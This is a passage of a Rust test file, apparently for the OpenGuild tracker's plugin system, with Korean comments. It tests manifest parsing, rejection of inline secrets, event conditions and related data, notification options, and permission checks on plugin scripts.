fn secret_checks_cover_named_and_inline_actions() {
    let e = parse(
        "name = \"t\"\nscope = [\"cli\"]\n[actions.sync.post]\nurl = \"https://x.test\"\nheaders = { Authorization = \"Pa55word\" }\n[[handlers]]\npost = [\"quest.created\"]\naction = \"sync\"\n",
    )
    .unwrap_err();
    assert!(e.contains("sync.headers.Authorization"), "{e}");
    let e = parse(
        "name = \"t\"\nscope = [\"cli\"]\n[[handlers]]\npost = [\"quest.created\"]\n[handlers.action.run]\ncommand = \"curl\"\nargs = [\"ghp_xxxxxxxxxxxxxxxx\"]\n",
    )
    .unwrap_err();
    assert!(e.contains("handlers[0].action.args[0]"), "{e}");
    assert!(
        parse(
            "name = \"t\"\nscope = [\"cli\"]\n[actions.token-sync.post]\nurl = \"https://x.test\"\n[[handlers]]\npost = [\"quest.created\"]\naction = \"token-sync\"\n",
        )
        .is_ok()
    );
    // 이름 붙인 동작이 쓰는 값도 입력란이 된다.
    let d = parse(
        "name = \"t\"\nscope = [\"cli\"]\n[actions.a.post]\nurl = \"https://x.test/${A_KEY}\"\nbody_env = { chat = \"CHAT\" }\n[[handlers]]\npost = [\"quest.created\"]\naction = \"a\"\n",
    )
    .unwrap();
    let keys: Vec<String> = d.effective_inputs().into_iter().map(|i| i.key).collect();
    assert_eq!(keys, vec!["A_KEY", "CHAT"]);
}

// ── DEV-405: with — 연결된 데이터 ──────────────────────────

fn with_line(post: &str, with: &str, call: &str) -> String {
    format!("{BASE}\n[[handlers]]\npost = [{post}]\nwith = [{with}]\ncall = \"{call}\"\n")
}

/// 받을 수 있는 것은 이벤트 대상의 종류가 정한다 — 틀리면 쓸 수 있는 것을 알려 준다.
#[test]
fn with_is_checked_against_what_the_events_can_give() {
    // 댓글은 퀘스트·캠페인에 달린다 — 둘의 것을 모두 받을 수 있다.
    assert!(
        parse(&with_line(
            "\"comment.added\"",
            "\"subject\", \"parent\", \"quests\"",
            "h"
        ))
        .is_ok()
    );
    let e = parse(&with_line("\"campaign.created\"", "\"parent\"", "h")).unwrap_err();
    assert!(e.contains("parent") && e.contains("subject, quests"), "{e}");
    let e = parse(&with_line("\"backup.created\"", "\"subject\"", "h")).unwrap_err();
    assert!(e.contains("없습니다"), "{e}");
    let e = parse(&with_line(
        "\"quest.created\"",
        "\"subject\", \"subject\"",
        "h",
    ))
    .unwrap_err();
    assert!(e.contains("두 번"), "{e}");
    // 동작 줄도 받을 수 있다 — 조건(`when`)이 그 데이터를 본다(REQ-025).
    assert!(
        parse(&format!(
            "{BASE}\n[[handlers]]\npost = [\"quest.created\"]\nwith = [\"subject\"]\naction = \"out\"\n[handlers.when]\n\"subject.tags\" = \"notify\"\n"
        ))
        .is_ok()
    );
    assert_eq!(
        related::available_for(&["quest.*".into()], crate::events::Phase::Post),
        vec!["subject", "parent", "children", "prereqs", "campaigns"]
    );
}

/// 함수는 이벤트 + `with` 개수만큼 인자를 받아야 한다 — 모자라면 적재 때 모양을 알려 준다.
#[test]
fn a_handler_with_with_needs_matching_parameters() {
    let _guard = env_lock();
    let home = fresh_tmp("witharity-home");
    unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
    let g = fresh_tmp("witharity");
    let dir = plugins_dir(&g).join("w");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join(MANIFEST),
        with_line("\"comment.added\"", "\"subject\", \"parent\"", "on_comment"),
    )
    .unwrap();
    std::fs::write(dir.join("main.rhai"), "fn on_comment(e) { }").unwrap();
    let l = load_all(&g);
    assert_eq!(l.errors.len(), 1, "{:?}", l.errors);
    assert!(
        l.errors[0].1.contains("fn on_comment(e, subject, parent)"),
        "{:?}",
        l.errors
    );

    std::fs::write(dir.join("main.rhai"), "fn on_comment(e, s, p) { }").unwrap();
    assert!(load_all(&g).errors.is_empty());

    unsafe { std::env::remove_var("OPENGUILD_HOME") };
    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// 파일에서 읽은 관계가 맞다 — 부모·하위·선행·캠페인, 캠페인의 퀘스트, 없는 것은 null.
#[tokio::test]
async fn related_data_is_read_from_the_guild_files() {
    use crate::events::Subject;
    let g = fresh_tmp("related");
    crate::repo::seed_guild_dir(&g).unwrap();
    let store = crate::Store::open(&g).await.unwrap();
    let mk = |title: &str, parent: Option<i64>| crate::models::CreateQuestRequest {
        quest_type_id: 1,
        title: title.into(),
        description: None,
        status_slug: "open".into(),
        urgency: Some(3),
        parent_quest_id: parent,
    };
    let top = crate::ops::quests::create_quest(&store, mk("부모", None))
        .await
        .unwrap();
    let kid = crate::ops::quests::create_quest(&store, mk("자식", Some(top.id)))
        .await
        .unwrap();
    let pre = crate::ops::quests::create_quest(&store, mk("선행", None))
        .await
        .unwrap();
    crate::ops::quests::add_prerequisite(
        &store,
        kid.id,
        crate::models::AddPrerequisiteRequest {
            prerequisite_id: pre.id,
        },
    )
    .await
    .unwrap();
    crate::ops::quests::set_quest_tags(&store, kid.id, vec!["notify".into()])
        .await
        .unwrap();
    let camp = crate::ops::campaigns::create_campaign(
        &store,
        crate::models::CreateCampaignRequest {
            title: "베타".into(),
            description: None,
            started_at: None,
            ended_at: None,
        },
    )
    .await
    .unwrap();
    crate::ops::campaigns::link_quest_by_slug(&store, camp.id, &kid.quest_id)
        .await
        .unwrap();

    let q = |id: &str| Subject {
        kind: "quest",
        id: id.into(),
    };
    let load = |s: &Subject, w: &str| related::load(&g, s, w);

    let sub = load(&q(&kid.quest_id), "subject");
    assert_eq!(sub["title"], "자식");
    assert_eq!(sub["tags"], json!(["notify"]));
    assert_eq!(sub["type"], "DEV");
    assert_eq!(load(&q(&kid.quest_id), "parent")["id"], top.quest_id);
    assert!(load(&q(&top.quest_id), "parent").is_null());
    assert_eq!(load(&q(&top.quest_id), "children")[0]["id"], kid.quest_id);
    assert_eq!(load(&q(&kid.quest_id), "prereqs")[0]["id"], pre.quest_id);
    assert_eq!(
        load(&q(&kid.quest_id), "campaigns")[0]["id"],
        camp.campaign_slug
    );
    assert_eq!(load(&q(&top.quest_id), "campaigns"), json!([]));
    let c = Subject {
        kind: "campaign",
        id: camp.campaign_slug.clone(),
    };
    assert_eq!(load(&c, "subject")["title"], "베타");
    assert_eq!(load(&c, "quests")[0]["id"], kid.quest_id);
    // 대상에 없는 것, 없는 대상.
    assert!(load(&c, "parent").is_null());
    assert!(load(&q("DEV-999"), "subject").is_null());

    let _ = std::fs::remove_dir_all(&g);
}

/// **이 기능이 풀려는 것** — "notify 태그가 붙은 퀘스트의 댓글만" 알리기. 댓글 이벤트에는 퀘스트
/// 태그가 없어서 지금까지는 못 했다.
#[tokio::test]
async fn a_comment_handler_can_see_its_quests_tags() {
    #[derive(Default)]
    struct Sent(std::sync::Mutex<Vec<serde_json::Value>>);
    impl runtime::Delivery for Sent {
        fn deliver(
            &self,
            _p: &Plugin,
            _a: &Action,
            _e: &crate::events::Event,
            b: &serde_json::Value,
            _v: &std::collections::BTreeMap<String, String>,
        ) -> Result<(), String> {
            self.0.lock().unwrap().push(b.clone());
            Ok(())
        }
    }
    let home = fresh_tmp("withtag-home");
    let g = fresh_tmp("withtag");
    crate::repo::seed_guild_dir(&g).unwrap();
    let dir = plugins_dir(&g).join("tagged");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join(MANIFEST),
        with_line("\"comment.added\"", "\"subject\"", "on_comment"),
    )
    .unwrap();
    std::fs::write(
        dir.join("main.rhai"),
        r#"fn on_comment(e, quest) {
             if quest.tags.contains("notify") { send("out", #{ q: quest.id, body: e.comment.body }) }
           }"#,
    )
    .unwrap();
    let store = crate::Store::open(&g).await.unwrap();
    let sent = std::sync::Arc::new(Sent::default());
    let loaded = {
        let _guard = env_lock();
        unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
        consent::enable_auto_allow(&g).unwrap();
        let l = store.install_plugins(Scope::Cli, sent.clone());
        unsafe { std::env::remove_var("OPENGUILD_HOME") };
        l
    };
    assert_eq!(loaded.active.len(), 1, "{:?}", loaded.errors);

    let mk = |title: &str| crate::models::CreateQuestRequest {
        quest_type_id: 1,
        title: title.into(),
        description: None,
        status_slug: "open".into(),
        urgency: Some(3),
        parent_quest_id: None,
    };
    let loud = crate::ops::quests::create_quest(&store, mk("알림 받을 것"))
        .await
        .unwrap();
    let quiet = crate::ops::quests::create_quest(&store, mk("조용한 것"))
        .await
        .unwrap();
    crate::ops::quests::set_quest_tags(&store, loud.id, vec!["notify".into()])
        .await
        .unwrap();
    for q in [&loud, &quiet] {
        crate::ops::comments::add_comment_entry(
            &store,
            &q.quest_id,
            "kim".into(),
            "봐 주세요".into(),
            None,
            false,
        )
        .await
        .unwrap();
    }
    assert!(store.drain_events(std::time::Duration::from_secs(5)));
    assert_eq!(
        sent.0.lock().unwrap().clone(),
        vec![json!({ "q": loud.quest_id, "body": "봐 주세요" })]
    );
    assert!(
        store.plugin_problems().is_empty(),
        "{:?}",
        store.plugin_problems()
    );

    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

// ── REQ-025: 조건 when ─────────────────────────────────────

fn when_line(post: &str, cond: &str) -> String {
    format!("{BASE}\n[[handlers]]\npost = [{post}]\naction = \"out\"\n[handlers.when]\n{cond}\n")
}

/// 값 하나 / 목록 중 하나 / (필드가 목록이면) 포함. 없는 경로는 안 맞는다.
#[test]
fn when_matches_values_lists_and_membership() {
    let ev = json!({
        "event": "quest.status_changed",
        "ok": true,
        "quest": { "id": "DEV-1", "tags": ["notify", "api"], "urgency": 2 },
        "change": { "from": "open", "to": "done" }
    });
    let extra = std::collections::BTreeMap::from([(
        "subject".to_string(),
        json!({ "tags": ["notify"], "status": "done" }),
    )]);
    let cond = |toml_src: &str| -> super::when::When { toml::from_str(toml_src).unwrap() };
    let m = |src: &str| super::when::matches(&cond(src), &ev, &extra);

    assert!(m("ok = true"));
    assert!(!m("ok = false"));
    assert!(m("\"change.to\" = \"done\""));
    assert!(m("\"change.to\" = [\"done\", \"closed\"]"));
    assert!(!m("\"change.to\" = [\"open\", \"closed\"]"));
    assert!(
        m("\"quest.tags\" = \"notify\""),
        "목록 필드는 포함이면 맞다"
    );
    assert!(m("\"quest.tags\" = [\"none\", \"api\"]"));
    assert!(!m("\"quest.tags\" = \"secret\""));
    assert!(m("\"quest.urgency\" = 2"));
    assert!(!m("\"quest.urgency\" = 3"));
    // 여럿이면 전부 만족해야 한다.
    assert!(m("ok = true\n\"change.to\" = \"done\""));
    assert!(!m("ok = true\n\"change.to\" = \"open\""));
    // 없는 경로.
    assert!(!m("\"comment.body\" = \"x\""));
    assert!(!m("\"quest.nope\" = \"x\""));
    // `with` 이름이 이벤트보다 먼저다.
    assert!(m("\"subject.status\" = \"done\""));
}

/// 오타 난 경로와 이상한 값은 적재 때 걸린다 — 조용히 "안 맞음" 이 되면 왜 안 도는지 모른다.
#[test]
fn when_paths_and_values_are_checked_at_load() {
    assert!(
        parse(&when_line(
            "\"quest.status_changed\"",
            "\"change.to\" = \"done\""
        ))
        .is_ok()
    );
    assert!(
        parse(&when_line(
            "\"quest.created\"",
            "ok = true\n\"quest.tags\" = \"notify\""
        ))
        .is_ok()
    );
    let e = parse(&when_line("\"quest.created\"", "\"comment.body\" = \"x\"")).unwrap_err();
    assert!(e.contains("comment") && e.contains("quest"), "{e}");
    let e = parse(&when_line(
        "\"quest.created\"",
        "\"quset.tags\" = \"notify\"",
    ))
    .unwrap_err();
    assert!(e.contains("quset"), "{e}");
    let e = parse(&when_line("\"quest.created\"", "[when.nested]\nx = 1")).unwrap_err();
    assert!(e.contains("글자") || e.contains("nested"), "{e}");
    // `with` 로 읽는 이름은 쓸 수 있다.
    assert!(
        parse(&format!(
            "{BASE}\n[[handlers]]\npost = [\"comment.added\"]\nwith = [\"subject\"]\ncall = \"h\"\n[handlers.when]\n\"subject.tags\" = \"notify\"\n"
        ))
        .is_ok()
    );
}

/// **액션 줄의 조건** — 스크립트 없이 "완료로 바뀐 것만" 보낸다. 조건은 `with` 로 읽은 데이터도 본다.
#[tokio::test]
async fn an_action_only_plugin_fires_only_when_the_condition_holds() {
    #[derive(Default)]
    struct Sent(std::sync::Mutex<Vec<String>>);
    impl runtime::Delivery for Sent {
        fn deliver(
            &self,
            _p: &Plugin,
            _a: &Action,
            e: &crate::events::Event,
            b: &serde_json::Value,
            _v: &std::collections::BTreeMap<String, String>,
        ) -> Result<(), String> {
            self.0.lock().unwrap().push(format!(
                "{} {}",
                e.name,
                b["quest"]["id"].as_str().unwrap_or("?")
            ));
            Ok(())
        }
    }
    let home = fresh_tmp("when-home");
    let g = fresh_tmp("when");
    crate::repo::seed_guild_dir(&g).unwrap();
    let dir = plugins_dir(&g).join("done-only");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join(MANIFEST),
        r#"
name  = "done-only"
scope = ["cli"]

[actions.out.post]
    url = "https://x.test"

[[handlers]]
    id     = "완료만"
    post   = ["quest.status_changed"]
    with   = ["subject"]
    action = "out"
    [handlers.when]
        ok               = true
        "change.to"      = ["done", "closed"]
        "subject.tags"   = "notify"
"#,
    )
    .unwrap();
    let store = crate::Store::open(&g).await.unwrap();
    let sent = std::sync::Arc::new(Sent::default());
    let loaded = {
        let _guard = env_lock();
        unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
        consent::enable_auto_allow(&g).unwrap();
        let l = store.install_plugins(Scope::Cli, sent.clone());
        unsafe { std::env::remove_var("OPENGUILD_HOME") };
        l
    };
    assert_eq!(loaded.active.len(), 1, "{:?}", loaded.errors);

    let mk = |title: &str| crate::models::CreateQuestRequest {
        quest_type_id: 1,
        title: title.into(),
        description: None,
        status_slug: "open".into(),
        urgency: Some(3),
        parent_quest_id: None,
    };
    let tagged = crate::ops::quests::create_quest(&store, mk("알림"))
        .await
        .unwrap();
    let plain = crate::ops::quests::create_quest(&store, mk("조용"))
        .await
        .unwrap();
    crate::ops::quests::set_quest_tags(&store, tagged.id, vec!["notify".into()])
        .await
        .unwrap();
    let to = |s: &str| crate::models::ChangeStatusRequest {
        status_slug: s.into(),
    };
    // 태그 붙은 것: 진행 중(조건 밖) → 완료(조건 안).
    crate::ops::quests::change_status(&store, tagged.id, to("in_progress"))
        .await
        .unwrap();
    crate::ops::quests::change_status(&store, tagged.id, to("done"))
        .await
        .unwrap();
    // 태그 없는 것은 완료해도 안 나간다.
    crate::ops::quests::change_status(&store, plain.id, to("done"))
        .await
        .unwrap();

    assert!(store.drain_events(std::time::Duration::from_secs(5)));
    assert_eq!(
        sent.0.lock().unwrap().clone(),
        vec![format!("quest.status_changed {}", tagged.quest_id)]
    );

    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// DEV-391: **댓글을 대상 문서로 거르고, 받는 쪽도 그 문서를 안다.** 스크립트 없이 바로 보내는 줄이
/// `with = ["subject"]` 를 적으면 본문의 `with.subject` 에 대상(제목 · 태그 · 상태)이 실린다 — 퀘스트에
/// 달렸든 캠페인에 달렸든 같은 자리에. 안 적은 줄에는 `with` 가 없다(읽지도 않는다).
#[tokio::test]
async fn an_action_line_hands_its_with_data_to_the_receiver() {
    #[derive(Default)]
    struct Sent(std::sync::Mutex<Vec<(String, serde_json::Value)>>);
    impl runtime::Delivery for Sent {
        fn deliver(
            &self,
            _p: &Plugin,
            a: &Action,
            _e: &crate::events::Event,
            b: &serde_json::Value,
            _v: &std::collections::BTreeMap<String, String>,
        ) -> Result<(), String> {
            let url = match a {
                Action::Post { url, .. } => url.clone(),
                _ => String::new(),
            };
            self.0.lock().unwrap().push((url, b.clone()));
            Ok(())
        }
    }
    let home = fresh_tmp("withbody-home");
    let g = fresh_tmp("withbody");
    crate::repo::seed_guild_dir(&g).unwrap();
    let dir = plugins_dir(&g).join("tagged");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join(MANIFEST),
        r#"
name  = "tagged"
scope = ["cli"]

[actions.tagged.post]
    url = "https://x.test/tagged"

[actions.plain.post]
    url = "https://x.test/plain"

[[handlers]]
    post   = ["comment.added"]
    with   = ["subject"]
    action = "tagged"
    [handlers.when]
        "subject.tags" = "notify"

[[handlers]]
    post   = ["comment.added"]
    action = "plain"
"#,
    )
    .unwrap();
    let store = crate::Store::open(&g).await.unwrap();
    let sent = std::sync::Arc::new(Sent::default());
    let loaded = {
        let _guard = env_lock();
        unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
        consent::enable_auto_allow(&g).unwrap();
        let l = store.install_plugins(Scope::Cli, sent.clone());
        unsafe { std::env::remove_var("OPENGUILD_HOME") };
        l
    };
    assert_eq!(loaded.active.len(), 1, "{:?}", loaded.errors);

    let mk = |title: &str| crate::models::CreateQuestRequest {
        quest_type_id: 1,
        title: title.into(),
        description: None,
        status_slug: "open".into(),
        urgency: Some(3),
        parent_quest_id: None,
    };
    let tagged = crate::ops::quests::create_quest(&store, mk("알림 받을 것"))
        .await
        .unwrap();
    let plain = crate::ops::quests::create_quest(&store, mk("조용한 것"))
        .await
        .unwrap();
    crate::ops::quests::set_quest_tags(&store, tagged.id, vec!["notify".into()])
        .await
        .unwrap();
    let camp = crate::ops::campaigns::create_campaign(
        &store,
        crate::models::CreateCampaignRequest {
            title: "베타".into(),
            description: None,
            started_at: None,
            ended_at: None,
        },
    )
    .await
    .unwrap();
    for slug in [&tagged.quest_id, &plain.quest_id] {
        crate::ops::comments::add_comment_entry(
            &store,
            slug,
            "a".into(),
            "댓글".into(),
            None,
            false,
        )
        .await
        .unwrap();
    }
    crate::ops::campaign_comments::add_entry(
        &store,
        &camp.campaign_slug,
        "a".into(),
        "캠페인 댓글".into(),
        None,
    )
    .await
    .unwrap();
    assert!(store.drain_events(std::time::Duration::from_secs(5)));

    let got = sent.0.lock().unwrap().clone();
    let to = |u: &str| {
        got.iter()
            .filter(|(url, _)| url.ends_with(u))
            .map(|(_, b)| b.clone())
            .collect::<Vec<_>>()
    };
    // 거르기: notify 태그가 붙은 퀘스트의 댓글만.
    let t = to("/tagged");
    assert_eq!(t.len(), 1, "{got:?}");
    assert_eq!(t[0]["target"]["id"], tagged.quest_id.as_str());
    // 받는 쪽이 대상을 안다 — 제목 · 태그 · 상태.
    assert_eq!(t[0]["with"]["subject"]["title"], "알림 받을 것", "{}", t[0]);
    assert_eq!(
        t[0]["with"]["subject"]["tags"],
        serde_json::json!(["notify"])
    );
    assert_eq!(t[0]["with"]["subject"]["status"], "open");
    // 이벤트의 `subject`({kind, id})는 그대로다 — 이름이 부딪히지 않는다.
    assert_eq!(
        t[0]["subject"],
        serde_json::json!({ "kind": "quest", "id": tagged.quest_id })
    );
    // `with` 를 안 적은 줄은 본문이 예전 그대로(세 댓글 모두, `with` 없음).
    let p = to("/plain");
    assert_eq!(p.len(), 3, "{got:?}");
    assert!(p.iter().all(|b| b.get("with").is_none()), "{p:?}");
    // 캠페인 댓글도 같은 모양의 대상 — 분기가 안 생긴다.
    let c = p
        .iter()
        .find(|b| b["target"]["kind"] == "campaign")
        .unwrap();
    assert_eq!(c["target"]["id"], camp.campaign_slug.as_str());

    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

// ── DEV-406: 스크립트가 길드에 시키는 일 ────────────────────

/// 알림과 백업이 **함수가 끝난 뒤** 실행된다. 권한에 없는 것은 그 일만 거절하고 기록한다.
/// 백업이 낸 이벤트는 자기에게 돌아오지 않는다([[DEV-401]]).
/// 표시 시간 · 갈 곳이 알림까지 온다. 옵션 없는 `notify(글)` 은 그대로다.
#[tokio::test]
async fn notify_carries_how_long_and_where_to() {
    use super::guild::NoticeOptions;
    #[derive(Default)]
    struct Said(std::sync::Mutex<Vec<(String, NoticeOptions)>>);
    impl super::guild::Notifier for Said {
        fn notify(&self, _plugin: &str, text: &str) -> Result<(), String> {
            let mut said = self.0.lock().unwrap();
            said.push((text.to_string(), NoticeOptions::default()));
            Ok(())
        }
        fn notify_with(
            &self,
            _plugin: &str,
            text: &str,
            options: &NoticeOptions,
        ) -> Result<(), String> {
            let mut said = self.0.lock().unwrap();
            said.push((text.to_string(), options.clone()));
            Ok(())
        }
    }
    let home = fresh_tmp("notice-home");
    let g = fresh_tmp("notice");
    crate::repo::seed_guild_dir(&g).unwrap();
    let dir = plugins_dir(&g).join("hand");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join(MANIFEST),
        r#"
name        = "hand"
scope       = ["cli"]
scripts     = ["main.rhai"]
permissions = ["notify"]

[[handlers]]
    id   = "생성"
    post = ["quest.created"]
    call = "on_created"
"#,
    )
    .unwrap();
    std::fs::write(
        dir.join("main.rhai"),
        r#"
        fn on_created(e) {
            notify("그냥");
            notify("빈 옵션", #{});
            notify("시간", #{ seconds: 2.5 });
            notify("계속", #{ seconds: 0 });
            notify("문서", #{ open: "dev-1" });
            notify("댓글", #{ seconds: 10, open: e.quest.id, comment: 3 });
            notify("생김", #{ icon: "created", open: e.quest.id });
        }
        "#,
    )
    .unwrap();
    let store = crate::Store::open(&g).await.unwrap();
    let said = std::sync::Arc::new(Said::default());
    {
        let _guard = env_lock();
        unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
        consent::enable_auto_allow(&g).unwrap();
        let l = store.install_plugins_with(
            Scope::Cli,
            std::sync::Arc::new(runtime::DropDelivery),
            said.clone(),
        );
        assert_eq!(l.active.len(), 1, "{:?}", l.errors);
        unsafe { std::env::remove_var("OPENGUILD_HOME") };
    }
    let q = crate::ops::quests::create_quest(
        &store,
        crate::models::CreateQuestRequest {
            quest_type_id: 1,
            title: "훅".into(),
            description: None,
            status_slug: "open".into(),
            urgency: Some(3),
            parent_quest_id: None,
        },
    )
    .await
    .unwrap();
    assert!(store.drain_events(std::time::Duration::from_secs(10)));

    let opts = |seconds, open: Option<&str>, comment| NoticeOptions {
        seconds,
        open: open.map(String::from),
        comment,
        icon: None,
    };
    assert_eq!(
        said.0.lock().unwrap().clone(),
        vec![
            ("그냥".to_string(), NoticeOptions::default()),
            ("빈 옵션".to_string(), NoticeOptions::default()),
            ("시간".to_string(), opts(Some(2.5), None, None)),
            ("계속".to_string(), opts(Some(0.0), None, None)),
            ("문서".to_string(), opts(None, Some("DEV-001"), None)),
            (
                "댓글".to_string(),
                opts(Some(10.0), Some(q.quest_id.as_str()), Some(3))
            ),
            (
                "생김".to_string(),
                NoticeOptions {
                    icon: Some("created".into()),
                    ..opts(None, Some(q.quest_id.as_str()), None)
                }
            ),
        ]
    );
    assert!(store.plugin_problems().is_empty());

    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// DEV-478: 알림과 실패가 알림함에 남고, 실패는 화면에도 바로 간다.
#[tokio::test]
async fn notices_and_problems_land_in_the_inbox() {
    #[derive(Default)]
    struct Shown(std::sync::Mutex<Vec<String>>);
    impl super::guild::Notifier for Shown {
        fn notify(&self, _plugin: &str, _text: &str) -> Result<(), String> {
            Ok(())
        }
        fn problem(&self, text: &str) {
            self.0.lock().unwrap().push(text.to_string());
        }
    }
    let home = fresh_tmp("inbox-home");
    let g = fresh_tmp("inbox");
    crate::repo::seed_guild_dir(&g).unwrap();
    let dir = plugins_dir(&g).join("hand");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join(MANIFEST),
        r#"
name        = "hand"
scope       = ["cli"]
scripts     = ["main.rhai"]
permissions = ["notify"]

[[handlers]]
    id   = "생성"
    post = ["quest.created"]
    call = "on_created"
"#,
    )
    .unwrap();
    std::fs::write(
        dir.join("main.rhai"),
        r#"
        fn on_created(e) {
            notify("새 퀘스트", #{ open: e.quest.id, comment: 2 });
            backup();
        }
        "#,
    )
    .unwrap();
    let store = crate::Store::open(&g).await.unwrap();
    let shown = std::sync::Arc::new(Shown::default());
    {
        let _guard = env_lock();
        unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
        consent::enable_auto_allow(&g).unwrap();
        let l = store.install_plugins_with(
            Scope::Cli,
            std::sync::Arc::new(runtime::DropDelivery),
            shown.clone(),
        );
        assert_eq!(l.active.len(), 1, "{:?}", l.errors);
        unsafe { std::env::remove_var("OPENGUILD_HOME") };
    }
    let q = crate::ops::quests::create_quest(
        &store,
        crate::models::CreateQuestRequest {
            quest_type_id: 1,
            title: "훅".into(),
            description: None,
            status_slug: "open".into(),
            urgency: Some(3),
            parent_quest_id: None,
        },
    )
    .await
    .unwrap();
    assert!(store.drain_events(std::time::Duration::from_secs(10)));

    let ib = crate::notices::inbox(&store.paths).unwrap();
    assert_eq!(ib.notices.len(), 2, "{:?}", ib.notices);
    let (problem, notice) = (&ib.notices[0], &ib.notices[1]);
    assert_eq!(notice.kind, crate::notices::Kind::Notify);
    assert_eq!(notice.plugin.as_deref(), Some("hand"));
    assert_eq!(notice.text, "새 퀘스트");
    assert_eq!(notice.open.as_deref(), Some(q.quest_id.as_str()));
    assert_eq!(notice.comment, Some(2));
    assert_eq!(problem.kind, crate::notices::Kind::Problem);
    assert!(problem.text.contains("backup"), "{}", problem.text);
    assert_eq!((ib.unread, ib.unread_problems), (2, 1));
    assert_eq!(shown.0.lock().unwrap().clone(), vec![problem.text.clone()]);

    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

#[tokio::test]
async fn a_script_can_notify_and_back_up_within_its_permissions() {
    #[derive(Default)]
    struct Said(std::sync::Mutex<Vec<String>>);
    impl super::guild::Notifier for Said {
        fn notify(&self, plugin: &str, text: &str) -> Result<(), String> {
            self.0.lock().unwrap().push(format!("{plugin}: {text}"));
            Ok(())
        }
    }
    let home = fresh_tmp("cmds-home");
    let g = fresh_tmp("cmds");
    crate::repo::seed_guild_dir(&g).unwrap();
    let dir = plugins_dir(&g).join("hand");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join(MANIFEST),
        r#"
name        = "hand"
scope       = ["cli"]
scripts     = ["main.rhai"]
permissions = ["notify"]

[[handlers]]
    id   = "생성"
    post = ["quest.created"]
    call = "on_created"

[[handlers]]
    id   = "백업 뒤"
    post = ["backup.created"]
    call = "on_backup"
"#,
    )
    .unwrap();
    std::fs::write(
        dir.join("main.rhai"),
        r#"
        fn on_created(e) {
            notify("새 퀘스트: " + e.quest.title);
            backup();                    // 권한에 없다 — 이 일만 거절된다
            notify("두 번째 줄");
        }
        fn on_backup(e) { notify("백업 알림: " + e.path) }
        "#,
    )
    .unwrap();
    let store = crate::Store::open(&g).await.unwrap();
    let said = std::sync::Arc::new(Said::default());
    {
        let _guard = env_lock();
        unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
        consent::enable_auto_allow(&g).unwrap();
        let l = store.install_plugins_with(
            Scope::Cli,
            std::sync::Arc::new(runtime::DropDelivery),
            said.clone(),
        );
        assert_eq!(l.active.len(), 1, "{:?}", l.errors);
        unsafe { std::env::remove_var("OPENGUILD_HOME") };
    }
    crate::ops::quests::create_quest(
        &store,
        crate::models::CreateQuestRequest {
            quest_type_id: 1,
            title: "훅".into(),
            description: None,
            status_slug: "open".into(),
            urgency: Some(3),
            parent_quest_id: None,
        },
    )
    .await
    .unwrap();
    assert!(store.drain_events(std::time::Duration::from_secs(10)));

    assert_eq!(
        said.0.lock().unwrap().clone(),
        vec!["hand: 새 퀘스트: 훅", "hand: 두 번째 줄"],
        "권한 없는 백업 때문에 뒤 줄까지 멈췄다"
    );
    let problems = store.plugin_problems();
    assert_eq!(problems.len(), 1, "{problems:?}");
    assert!(
        problems[0].contains("권한") && problems[0].contains("backup"),
        "{problems:?}"
    );
    assert!(
        std::fs::read_dir(g.join(".guild/backups/snapshots"))
            .map(|d| d.count())
            .unwrap_or(0)
            == 0,
        "권한 없는 백업이 실제로 만들어졌다"
    );

    let _ = std::fs::remove_dir_all(&g);
    let _ = std::fs::remove_dir_all(&home);
}

/// 권한을 밝히면 백업이 실제로 만들어지고, 그 백업이 낸 이벤트는 **자기에게 돌아오지 않는다**.
/// 어느 줄에서든 `query()` 로 읽는다 — 멈추지 않고, `pre` 는 바뀌기 전, `post` · `wait` 는 바뀐 뒤의 길드를 본다.
#[tokio::test]
async fn query_works_from_every_kind_of_event_line() {
    #[derive(Default)]
    struct Said(std::sync::Mutex<Vec<String>>);
    impl super::guild::Notifier for Said {
        fn notify(&self, _plugin: &str, text: &str) -> Result<(), String> {
            self.0.lock().unwrap().push(text.to_string());
            Ok(())
        }
    }
    let home = fresh_tmp("query-line-home");
    let g = fresh_tmp("query-line");
    crate::repo::seed_guild_dir(&g).unwrap();
    let dir = plugins_dir(&g).join("reader");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join(MANIFEST),
        r#"
name        = "reader"
scope       = ["cli"]
scripts     = ["main.rhai"]
permissions = ["notify", "query"]

[[handlers]]
    pre  = ["quest.status_changed"]
    call = "before"
[[handlers]]
    post = ["quest.status_changed"]
    wait = true
    call = "waited"
[[handlers]]
    post = ["quest.status_changed"]
    call = "after"
"#,
    )
    .unwrap();
    std::fs::write(
        dir.join("main.rhai"),
        r#"
        fn see(line, e) { notify(line + " " + query("quest", "id:" + e.quest.id)[0].status); }
        fn before(e) { see("pre", e); }
        fn waited(e) { see("wait", e); }
        fn after(e) { see("post", e); }
        "#,
    )
    .unwrap();
    let store = crate::Store::open(&g).await.unwrap();
    let said = std::sync::Arc::new(Said::default());
    {
        let _guard = env_lock();
        unsafe { std::env::set_var("OPENGUILD_HOME", &home) };
        consent::enable_auto_allow(&g).unwrap();
        let l = store.install_plugins_with(
            Scope::Cli,
            std::sync::Arc::new(runtime::DropDelivery),
            said.clone(),
        );
        assert_eq!(l.active.len(), 1, "{:?}", l.errors);
        unsafe { std::env::remove_var("OPENGUILD_HOME") };
    }
